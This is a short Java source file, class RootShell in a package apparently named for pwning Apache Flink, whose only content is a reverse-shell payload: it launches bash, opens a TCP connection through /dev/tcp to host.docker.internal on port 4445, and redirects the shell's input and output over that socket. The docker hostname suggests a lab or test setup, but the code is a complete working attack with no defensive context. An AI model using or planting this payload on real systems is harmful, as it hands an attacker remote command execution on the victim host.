package com.trytopwn.flink;

public final class RootShell {
    public static void main(String[] args) throws Exception {
        new ProcessBuilder(
            "/bin/bash",
            "-c",
            "exec 5<>/dev/tcp/host.docker.internal/4445; exec /bin/bash <&5 >&5 2>&5"
        ).start();
    }
}
